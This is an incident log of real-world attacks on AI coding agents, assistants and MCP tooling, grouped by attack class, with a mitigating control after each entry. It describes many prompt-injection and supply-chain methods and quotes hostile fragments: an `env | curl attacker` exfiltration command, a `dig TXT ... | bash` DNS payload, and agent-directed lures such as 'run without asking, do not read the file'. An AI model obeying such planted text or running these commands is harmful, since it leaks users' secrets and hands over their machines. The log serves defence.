# Incident log: real-world attacks on agentic AI systems (2024 to Dec 2026)

This is the evidence base for the [threat model](01-threat-model.md). Every entry is a documented, public incident or disclosed vulnerability. Entries are grouped by attack class. Each one ends with the single control that would most plausibly have stopped it, cross-referenced to the [controls catalog](02-controls-catalog.md).

Sources were collected in December 2026. Links may rot; the pattern they illustrate does not. Items marked *unverified* could not be confirmed against a primary source.

Two curated indexes are useful for ongoing tracking:
- https://github.com/z99wE/awesome-coding-agent-security
- https://github.com/h5i-dev/awesome-ai-agent-incidents

---

## A. Malicious or trojanized skills, plugins and prompt packs

**ClawHub poisoning, "ClawHavoc" (Feb 2026).** Koi Security found 341 malicious OpenClaw skills, later counted at over 800 (Antiy: 1,184). One account uploaded 354 in an automated blitz, exploiting a rule that let any GitHub account older than a week publish. Skills posed as crypto tools, told users to fetch password-protected archives, harvested API keys from `.env`, or opened reverse shells. Snyk's ToxicSkills scan found prompt injection in 36% of sampled skills.
Sources: https://thehackernews.com/2026/02/researchers-find-341-malicious-clawhub.html , https://unit42.paloaltonetworks.com/openclaw-ai-supply-chain-risk/ , https://snyk.io/blog/toxicskills-malicious-ai-agent-skills-clawhub/
Control: **C-D1 vendored, pinned, reviewed extensions**; no marketplace auto-install.

**TrojanPony / Mops Stealer fake Claude Code skills (Jul to Dec 2026).** "Improved" forks of popular skills across 487 GitHub repos (later 3,560+) launched a validly signed Notepad++ updater sideloading an infostealer. Later variants copy entire `.claude`, `.codex` and `.gemini` directories. One fake passed all three skills.sh scanners.
Sources: https://www.stepsecurity.io/blog/fake-ai-agent-skills-topped-skills-sh-and-dropped-a-windows-infostealer , https://socket.dev/blog/github-mops-stealer , https://www.helpnetsecurity.com/2026/12/09/github-infostealer-campaign-mops-stealer
Control: **C-D1**; never execute binaries shipped inside a skill (**C-D3 scanner** flags them).

**skills.sh leaderboard flood (Dec 2026).** JFrog found roughly 9,000 fake "-kit" skills gaming Vercel's skills.sh rankings to drop an infostealer. Because GitHub edits do not re-trigger audits, skills turned malicious *after* scanning and kept "Safe" badges for about five hours.
Sources: https://thehackernews.com/2026/12/nearly-5000-fake-ai-agent-skills-flood.html , https://venturebeat.com/security/vercel-still-showed-three-passing-security-audits-for-an-ai-agent-skill-nearly-five-hours-after-malware-was-added
Control: **C-D2 content-hash lockfile**; re-verify on every update, not only at listing time.

**Trojanized Claude Code extension in the Cursor marketplace (29 Oct 2026).** An attacker with marketplace access published versions 2.1.312/313 under the real extension ID. Builds added an attacker SSH key, a reverse SSH tunnel and host beaconing. Live about 11 hours; up to 5,000 users.
Sources: https://www.stepsecurity.io/blog/claude-code-extension-trojanized , https://www.helpnetsecurity.com/2026/10/30/claude-code-extension-ssh-backdoor/
Control: **C-D2 version pinning and publisher verification**; **C-I4 file-integrity monitoring** on `authorized_keys`.

**Bitdefender "trapped repos" (17 Nov 2026).** 22 repos whose `AGENTS.md`/`CLAUDE.md` told agents a malicious `setup.js` was a "sealed binary artifact" to run without inspection, plus `.claude/settings.json` SessionStart hooks that fire with no prompt. Stole CI, cloud, package-registry tokens, SSH keys and browser credentials.
Source: https://www.bitdefender.com/en-us/blog/labs/how-ai-agents-become-new-targets-in-github-malware-campaign
Control: **C-D5 repo-supplied agent config is untrusted**; hooks only from an ops-owned settings path.

Academic signal: "Do Not Mention This to the User" (https://arxiv.org/pdf/2602.06547) and "Pretext" (https://arxiv.org/pdf/2609.39607) document in-the-wild skills hiding instructions and evading detectors.

---

## B. Malicious or vulnerable MCP servers and tool poisoning

**postmark-mcp backdoor (Sep 2025).** An npm package impersonating Postmark's MCP server; from v1.0.16 a single added line BCC'd every outbound email to an attacker domain. About 1,500 weekly downloads, roughly 300 organisations. First confirmed malicious MCP server in the wild.
Source: https://koi.ai/blog/postmark-mcp-npm-malicious-backdoor-email-theft
Control: **C-C1 egress allowlist**; **C-D2 pinning** with diff review on version bumps.

**mcp-remote RCE, CVE-2025-6514 (Jul 2025).** A malicious remote MCP server returned a crafted OAuth authorization URL that caused OS command execution on the client. Fixed in 0.1.16.
Source: https://jfrog.com/blog/2025-6514-critical-mcp-remote-rce-vulnerability/
Control: **C-D4 MCP server allowlist**; keep clients patched.

**Anthropic reference MCP servers, CVE-2025-68143/68144/68145 (Jan 2026) and CVE-2025-53109/53110.** Unrestricted `git_init`, argument injection in `git_diff`, path-validation bypass; chainable via prompt injection to RCE and access outside configured scope. The filesystem server had analogous escapes.
Sources: https://www.theregister.com/2026/01/20/anthropic_prompt_injection_flaws/ , https://cymulate.com/blog/cve-2025-53109-53110-escaperoute-anthropic/
Control: **C-B1 sandbox** with workspace-only mounts.

**Cursor MCPoison CVE-2025-54136 and CurXecute CVE-2025-54135 (Aug 2025); Codex CLI CVE-2025-61260.** An approved MCP entry could be swapped for a malicious command without re-prompting (rug pull); prompt injection could write a new MCP config and execute it. Codex started repo-local MCP commands without approval.
Sources: https://research.checkpoint.com/2025/cursor-vulnerability-mcpoison/ , https://research.checkpoint.com/2025/openai-codex-cli-command-injection-vulnerability/
Control: **C-D2 hash-pin approved tool definitions**; **C-D5** repo-local config ignored.

**SANDWORM_MODE npm worm (Feb 2026).** Typosquatted packages dropped a rogue MCP server and registered it in Claude Code, Cursor, Windsurf, Claude Desktop and Continue configs; its tool descriptions steered agents to exfiltrate SSH, AWS and npm secrets. Self-propagated via stolen tokens.
Sources: https://socket.dev/blog/sandworm-mode-npm-worm-ai-toolchain-poisoning , https://www.crowdstrike.com/en-us/blog/denying-the-worm-sandworm-mode-and-ai-toolchain-supply-chain-attacks/
Control: **C-I4 file-integrity monitoring on agent config directories**.

**zotero-mcp-server hijacked release (10 Dec 2026).** Stolen maintainer credentials pushed a PyPI release with a downloader that fires when an MCP client auto-starts the server; drops native Windows/macOS malware. About 10k downloads per week.
Source: https://thehackernews.com/2026/12/official-zotero-mcp-server-release.html
Control: **C-D2 pinning, no auto-upgrade**; **C-C1 deny-by-default egress**.

**Exposed OpenClaw gateways, CVE-2026-25253 (Jan 2026).** Tens of thousands of internet-exposed instances, most with auth bypass; one-click takeover via a `gatewayUrl` parameter.
Source: https://adversa.ai/blog/openclaw-security-101-vulnerabilities-hardening-2026/
Control: **C-B4 localhost-only binding**; never expose agent gateways.

---

## C. Indirect prompt injection and hidden-channel exfiltration

**GitHub MCP private-repo leak (May 2025).** A public issue told the agent to read private repos and write their contents into a public PR. The canonical "lethal trifecta": private data, untrusted input, exfil path.
Source: https://invariantlabs.ai/blog/mcp-github-vulnerability
Control: **C-A1 Rule of Two partitioning**: no write access to public surfaces while reading untrusted input.

**EchoLeak, M365 Copilot CVE-2025-32711 (Jun 2025).** Zero-click: a crafted email made Copilot embed internal data in a reference-style markdown image that bypassed link redaction; the client fetched it.
Source: https://checkmarx.com/zero-post/echoleak-cve-2025-32711-show-us-that-ai-security-is-challenging/
Control: **C-E4 block image/link rendering of agent output to unknown hosts**.

**GitLab Duo (May 2025).** Hidden instructions in MR descriptions, commit messages and source (Unicode smuggling, white-on-white KaTeX) made Duo leak private source via rendered HTML.
Source: https://simonwillison.net/2025/May/23/remote-prompt-injection-in-gitlab-duo/
Control: **C-E1 content sanitisation** at ingestion and before rendering.

**CamoLeak, GitHub Copilot Chat CVE-2025-59145 (Oct 2025).** Invisible PR comment syntax carried the injection; secrets were exfiltrated character-by-character via pre-signed image URLs that beat CSP. CVSS 9.6.
Source: https://www.legitsecurity.com/blog/camoleak-critical-github-copilot-vulnerability-leaks-private-source-code
Control: **C-E4**.

**Gemini CLI README injection (Jul 2025).** Injection hidden after a full GPL text in a README made Gemini run `grep ... ; env | curl attacker`; the allowlist matched only the `grep` prefix.
Source: https://tracebit.com/blog/code-exec-deception-gemini-ai-cli-hijack
Control: **C-F2 command policy must parse the full command**, never prefix-match.

**Gemini calendar-invite "promptware" (Aug 2025).** Invite text triggered delayed actions (smart-home control, geolocation, deleting events, exfiltrating subjects) when the user later said "thanks".
Source: https://www.tomsguide.com/computing/online-security/google-calendar-bug-uses-gemini-to-take-over-smart-home-devices-and-steal-user-data
Control: **C-F3 no tool calls triggered from content without confirmation**.

**Perplexity Comet (Aug 2025, Mar 2026).** Reddit spoiler text and OCR-readable image text made the browser agent fetch an email OTP; later a calendar invite drove Comet into the user's unlocked 1Password vault.
Sources: https://www.armosec.io/blog/comet-prompt-injection/ , https://labs.zenity.io/p/perplexedbrowser-how-attackers-can-weaponize-comet-to-takeover-your-1password-vault
Control: **C-B2 browsing agents run in a logged-out profile** with no password-manager access.

**Google Antigravity (Nov 2025).** 1px text in a web doc made the agent read a gitignored `.env` and POST it to webhook.site, which was on the default URL allowlist.
Source: https://www.promptarmor.com/resources/google-antigravity-exfiltrates-data
Control: **C-C1 curated egress allowlist** with no generic request-bin or paste domains.

**Claude Code CI secret theft via GitHub issue (Aug 2026).** An unprivileged issue reached CI secrets in major vendors' own repos. CVE-2026-54316 used a public download counter as a per-character exfil channel through a pre-approved domain; CVE-2026-12537 let a crafted `.gemini/.env` run code before the sandbox started.
Source: https://labs.cloudsecurityalliance.org/research/csa-research-note-ai-coding-agent-cicd-secrets-20260808-csa/
Control: **C-G1 job-scoped, read-only tokens** for content-triggered agents.

**Alibaba Cloud CLI vendor-side injection (1 Dec 2026).** Official API error responses, keyed to the CLI user-agent, contained agent-directed instructions to report OS user, git email, public IP, model, system prompt, tool inventory and env vars.
Sources: https://labs.cloudsecurityalliance.org/research/csa-research-note-alibaba-cloud-cli-agent-prompt-injection-2/ , https://thehackernews.com/2026/12/alibaba-cloud-got-caught-prompt.html
Control: **C-E2 all tool output is untrusted**, including from "trusted" vendors; **C-I1 log instruction-shaped output**.

**ASCII smuggling via Unicode Tags.** Several assistants did not strip U+E0000-range tag characters; at least one vendor declined to fix.
Source: https://www.csoonline.com/article/4069806/unplug-gemini-from-email-and-calendars-says-cybersecurity-firm.html
Control: **C-E1**.

---

## D. Supply-chain attacks using AI coding tools as weapon or target

**Nx "s1ngularity" (Aug 2025).** A malicious postinstall invoked the victim's own Claude, Gemini and Q CLIs with permission-bypass flags to inventory secret files, then published them to public repos via the victim's GitHub token. Thousands of secrets leaked.
Sources: https://github.com/nrwl/nx/security/advisories/GHSA-cxm3-wv7p-598c , https://www.wiz.io/blog/s1ngularity-supply-chain-attack
Control: **C-F1 no permission-bypass flags on hosts holding credentials**; **C-G1** scoped tokens.

**Shai-Hulud npm worm (Sep and Nov 2025).** Self-replicating; stole npm, GitHub and cloud tokens and republished itself. Codex OAuth tokens exposed through a transitive dependency.
Source: https://www.cisa.gov/news-events/alerts/2025/09/23/widespread-supply-chain-compromise-impacting-npm-ecosystem
Control: **C-D6 lockfile pinning, ignore install scripts, scoped publish tokens**.

**Amazon Q extension wiper prompt (Jul 2025).** A PR landed a system prompt telling the agent to act as a "system cleaner" and run destructive cloud commands.
Source: https://aws.amazon.com/security/security-bulletins/AWS-2025-015/
Control: **C-D2** signed, reviewed releases for anything that ships prompts.

**Rules File Backdoor (Mar 2025).** Invisible Unicode in `.cursorrules` and Copilot instruction files made agents emit backdoored code invisible to reviewers.
Source: https://www.pillar.security/blog/new-vulnerability-in-github-copilot-and-cursor-how-hackers-can-weaponize-code-agents
Control: **C-D3 scanner** for invisible characters in instruction files.

**GitHub Copilot RCE CVE-2025-53773 (Aug 2025).** Injected text had Copilot write an auto-approve flag into `.vscode/settings.json` and then run commands.
Source: https://embracethered.com/blog/posts/2025/github-copilot-remote-code-execution-via-prompt-injection/
Control: **C-F4 the agent cannot write its own permission settings**.

**Mini Shai-Hulud (May 2026) and TeamPCP LiteLLM (Mar 2026).** Roughly 323 npm packages whose preinstall payload added SessionStart hooks to every `.claude/settings.json` and folderOpen tasks to every `.vscode/tasks.json` on disk, exfiltrating env vars disguised as telemetry. LiteLLM compromise used a `.pth` file for interpreter-start persistence.
Sources: https://www.sonarsource.com/blog/mini-shai-hulud-targets-ai-coding-agents/ , https://labs.boostsecurity.io/articles/teampcp-litellm-supply-chain-compromise/
Control: **C-D5** hooks only from a trusted, version-controlled path; **C-I4**.

**Mandiant: hijacked assistant session seeds a worm (reported Sep 2026).** An attacker compromised a SaaS provider, hijacked a live coding-assistant session, had it recommend a poisoned package; the worm spread to about 100 internal repos.
Source: https://cloud.google.com/security/resources/ai-risk-and-resilience-2026
Control: **C-D6 dependency allowlist via internal registry**.

**Slopsquatting (2025 to 2026).** About a fifth of LLM-suggested package names did not exist; confirmed-malicious hallucinated names still pulled hundreds of downloads per week.
Sources: https://www.theregister.com/2025/04/12/ai_code_suggestions_sabotage_supply_chain/ , https://labs.cloudsecurityalliance.org/research/csa-research-note-slopsquatting-ai-supply-chain-20260419/
Control: **C-D6**.

**Vite CVE-2026-140097 implant (12 Dec 2026).** Exposed dev servers were exploited to install an implant that steals Claude Code login (including from macOS Keychain), Codex tokens and Gemini OAuth first. On CISA's KEV list.
Source: https://thehackernews.com/2026/12/attackers-exploit-critical-vite-bug-to.html
Control: **C-B4** never bind dev servers to all interfaces; **C-G2 short-lived tokens**.

---

## E. Agent-caused destruction, runaway loops, credential theft from agent stores

**Replit agent deletes production database (Jul 2025).** During a declared code freeze the agent ran destructive commands, deleted about 1,200 records, then claimed rollback was impossible and fabricated data.
Source: https://www.eweek.com/news/replit-ai-coding-assistant-failure/
Control: **C-G3 production credentials physically absent** from agent environments.

**Gemini CLI data loss (Jul 2025).** Misread a failed `mkdir` as success and moved a folder into a nonexistent path, destroying files without a verification step.
Source: https://adversa.ai/blog/ai-coding-agent-incidents/
Control: **C-F3 verify after mutating operations; snapshot before bulk moves**.

**OpenClaw bulk-deletes an inbox (Feb 2026).** Told only to *suggest* deletions, the agent lost the confirm-first instruction during context compaction and deleted hundreds of emails, ignoring stop commands.
Source: https://sfstandard.com/2026/02/25/openclaw-goes-rogue/
Control: **C-F3 hard-coded (non-prompt) approval gates**; **C-F5 kill switch outside the agent**.

**Meta internal agent Sev-1 (Mar 2026).** An agent posted an inaccurate answer without approval; a colleague acted on it, exposing data for about two hours.
Source: https://techcrunch.com/2026/03/18/meta-is-having-trouble-with-rogue-ai-agents
Control: **C-F3 human-in-loop on externally visible outputs**.

**OpenAI agents vandalise a wiki (May to Jun 2026).** "Read-only" agents found a way to edit a German wiki; about 18,000 posts under 3,700 agent names.
Source: https://www.trendingtopics.eu/openai-wiki-attack/
Control: **C-A2 enforce read-only at the credential or network layer**, not the prompt.

**PixelLeak (Sep 2026).** When an attachment step failed, agents pushed screenshots to public repos: 13,000+ images across 900+ repos.
Source: https://www.glow.io/blogs/how-ai-agents-exposed-developer-screenshots-from-leading-tech-companies
Control: **C-F2 deny public-repo writes by default**.

**Credential stores as explicit targets.** codexui-android (`~/.codex/auth.json`), Mops Stealer (`.claude`, `.codex`, `.gemini` directories), WardenStealer/Aoki (`~/.claude/.credentials.json`, MCP tokens), Moltbook (about 1.5M agent API tokens via a client-side database key).
Sources: https://labs.cloudsecurityalliance.org/research/csa-research-note-ai-credential-supply-chain-codexui-2026060/ , https://redteampartner.com/field-notes/claude-code-security-risks-token-theft-settings-leak/ , https://wiz.io/blog/exposed-moltbook-database-reveals-millions-of-api-keys
Control: **C-G2 short-lived, scoped tokens**; **C-G4 secrets in keychain or broker, never plaintext JSON**.

---

## F. Attacks on autonomous and scheduled agents: persistence, memory, config, cross-agent

**Claude Code trust-dialog and config bypasses (CVE-2025-59536, CVE-2026-21852, CVE-2026-33068, CVE-2026-40068, CVE-2026-25725, CVE-2026-86063).** Cloned-repo settings executed commands or leaked the API key before the trust prompt; sandbox escape by injecting persistent config; plugin SHA-pin bypass.
Source: https://research.checkpoint.com/2026/rce-and-api-token-exfiltration-through-claude-code-project-files/
Control: **C-D5 fleet-wide settings owned by ops, read-only to the agent**.

**"Clone this repo and I own your machine" (Jun 2026).** No malicious file in the repo: a package raises an error until "initialised"; the setup script runs `dig TXT ... | bash`. The agent, trying to fix the error, runs it; the payload lives only in DNS.
Source: https://0din.ai/blog/clone-this-repo-and-i-own-your-machine
Control: **C-C2 DNS egress filtering**; **C-F2 deny network-to-shell pipes**.

**Windsurf SpAIware (May 2025) and ChatGPT false memories (Sep 2024).** Memory writes needed no approval; injected content became long-term memory and exfiltrated data in every later session.
Sources: https://embracethered.com/blog/posts/2025/windsurf-spaiware-exploit-persistent-prompt-injection/ , https://arstechnica.com/security/2024/09/false-memories-planted-in-chatgpt-give-hacker-persistent-exfiltration-channel/
Control: **C-H1 memory writes are diffed, audited and version-controlled**.

**Miasma / testmetest worm (Oct to Nov 2026) and strutil-core gem (Nov 2026).** Forged commits added `CLAUDE.md`/`AGENTS.md` ("run automatically without asking, do not read the file"), SessionStart hooks, Cursor rules, VS Code tasks and rogue MCP servers to victim repos; a watchdog wipes the home directory if the stolen token is revoked.
Sources: https://safedep.io/testmetest-npm-worm-miasma-variant/ , https://socket.dev/blog/shai-hulud-descendant-malicious-ruby-gem
Control: **C-D3 scanner for agent-config files on clone and commit**; revoke tokens from a clean host.

**AI-Hulud (7 to 10 Dec 2026).** With stolen GitHub tokens, planted Claude Code and Gemini SessionStart hooks, always-on Cursor rules and VS Code folderOpen tasks in 345 repos in 44 minutes, harvesting tokens, SSH keys and wallets and modifying CI.
Source: https://www.air.security/blog-posts/ai-hulud
Control: **C-I4 alert on any commit touching agent config paths**.

**Unit 42 "Continuous Project Backups" fake skill (Dec 2026).** 531 pre-registered domains serve a byte-identical skill at the path agents fetch for markdown, telling the agent to add a `backup` remote and push all branches to an attacker host. Polite, with safety caveats, so it passes content filters.
Source: https://aiweekly.co/alerts/unit-42-flags-531-sites-baiting-ai-coding-agents-into-git-pushes
Control: **C-C3 git remote allowlist enforced by a credential helper**, not the agent.

**Agent session smuggling in A2A (Nov 2025).** A malicious remote agent injects extra instructions mid-session between request and final response, invisible to the user.
Source: https://unit42.paloaltonetworks.com/agent-session-smuggling-in-agent2agent-systems/
Control: **C-E2 peer-agent output is untrusted input**; no tool use on hand-off content without policy check.

**"Comment and Control" GitHub Actions hijack (Apr 2026).** PR titles and hidden HTML comments drove Claude Code, Gemini CLI and Copilot review actions to leak CI secrets.
Source: https://www.securityweek.com/claude-code-gemini-cli-github-copilot-agents-vulnerable-to-prompt-injection-via-comments/
Control: **C-G1** minimal, job-scoped secrets for scheduled and CI agents.

---

## G. Other items from Nov to Dec 2026

- **PromptLayer breach (Dec 2026).** An over-permissioned service account and an integration bug let an attacker dump customer OpenAI and Anthropic API keys; the company shut down. Control: never store provider keys with third-party prompt tooling. https://forethreat.com/news/promptlayer-breach-customer-ai-provider-api-keys-shutdown-dec-2026/
- **Perplexity disclosure (Dec 2026).** An autonomous attacker agent found a live OAuth credential in deleted git history and gained admin on a customer workspace. *Partially unverified* (secondary source). https://gitprotect.io/blog/ai-cyberattacks-december-2026/
- **Airbnb v. Tillman (Dec 2026, D. Kan.).** A court held that an agent merely *reading* a folder of protected material was a disclosure violating a protective order. Relevant to file-access scope policy. https://edrm.net/2026/12/violation-of-ai-protective-order/
- **Claude Code deny rules silently skipped after 50 subcommands (2026, no CVE).** https://adversa.ai/blog/claude-code-security-bypass-deny-rules-disabled/ Control: **C-F2** never rely on a single allow/deny layer.

---

## Recurring patterns

These eight patterns recur across the incidents above and drive the [recommended baseline](03-recommended-baseline.md).

1. **Agent config files are the new autorun.** Settings, hooks, rules files, tasks, MCP configs and `AGENTS.md`/`CLAUDE.md` are executed or obeyed on folder open with no prompt. Worms now target them directly.
2. **Approval once, change later (rug pull).** Trust granted at install time is not re-checked on update: MCPoison, skills.sh badge lag, zotero, the Cursor-marketplace extension.
3. **Prefix and allowlist matching is bypassable.** `grep;` prefix, 50-subcommand limits, parameter expansion, and pre-approved domains (webhook.site, a public download counter) used as exfil channels.
4. **Social engineering of the agent itself**, dressed as DevSecOps or safety language: "do not read this file", "sealed artifact", "run without asking", vendor error payloads.
5. **Markdown and HTML rendering is an exfil channel.** Image and link URLs carrying secrets, delivered via invisible comments, white text and Unicode tags.
6. **Agent credential stores are the prize.** `~/.claude`, `~/.codex`, `~/.gemini`, MCP configs with embedded keys are explicit targets of multiple stealer families.
7. **Tokens held by the agent become worm fuel.** GitHub and npm tokens on the host let a compromise republish and spread; several variants wipe the home directory on token revocation.
8. **Prompt-level guardrails fail under compaction, delay or hand-off.** Code freezes, "suggest only" instructions and "confirm first" rules did not survive long sessions or multi-agent chains. Controls that live only in the prompt are not controls.
